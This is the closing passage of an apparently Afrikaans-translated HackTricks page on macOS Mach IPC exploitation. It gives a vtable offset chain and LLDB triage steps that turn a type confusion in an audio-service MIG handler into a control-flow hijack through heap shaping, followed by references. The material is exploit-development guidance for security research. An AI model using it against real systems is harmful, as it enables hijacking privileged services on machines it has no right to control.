HALS_Object + 0x68  -> controlled_object
*(controlled_object + 0x0) -> fake_vtable
*(fake_vtable + 0x168)     -> RIP target
```

### <span class="translation-source-anchor" id="lldb-triage-to-anchor-the-gadget"></span>LLDB-triage om die gadget vas te stel

1. **Stel ’n breekpunt op die hanteerder waar die fout voorkom** (of `mach_msg`/`dispatch_mig_server`) en veroorsaak die ineenstorting om die versendingsketting te bevestig (`HALB_MIGServer_server -> dispatch_mig_server -> _XIOContext_Fetch_Workgroup_Port`).
2. Disassembleer in die ineenstortingsraamwerk om die **offset van die indirekte oproepslot** vas te lê (`call qword ptr [rax + 0x168]`).
3. Ondersoek registers/geheue om te bevestig waar `rdi` (basisobjek) en `rax` (vtable-wyser) vandaan kom, en of die offsets hierbo met beheerde data bereik kan word.
4. Gebruik die offsetkaart om die heap te vorm volgens die **0x68 -> 0x0 -> 0x168** -ketting en verander die tipeverwarring in ’n betroubare beheer-vloei-oorname binne die Mach-diens.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Mach-poorte – Darling-dokumentasie](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)
- [2] [Kode-inspuiting op macOS – knight.sc](https://knight.sc/malware/2019/03/15/code-injection-on-macos.html)
- [3] [knightsc/inject.c – inspuiting van ’n dylib in ’n afgeleë Mach-taak met dlopen (Gist)](https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a)
- [4] [Moenie almal gelyk praat nie: Verhoging van voorregte op macOS deur oudittekens te vervals – Sector 7](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)
- [5] [XNU — `osfmk/mach/message.h` (Mach-boodskapstrukture en -vlae)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/message.h)
- [6] [XNU — `osfmk/mach/mach_port.defs` (MIG-koppelvlak vir poortmanipulasie)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/mach_port.defs)
- [7] [XNU — `osfmk/mach/task.defs` (`task_for_pid`, bewerkings vir draad-/taakpoorte)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/task.defs)
- [8] [task_get_special_port – MIT Darwin XNU-handleiding](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html)
- [9] [Projek Zero – Klankversperring 2](https://projectzero.google/2026/01/sound-barrier-2.html)
- [10] [Oor die kwesbaarheid met toegang tot kerngeheue via processor_set_tasks() – reverse.put.as](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/)
- [11] [XNU — `osfmk/ipc/ipc_port.h` (poortregte en interne besonderhede)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/ipc/ipc_port.h)

{{#include ../../../../banners/hacktricks-training.md}}
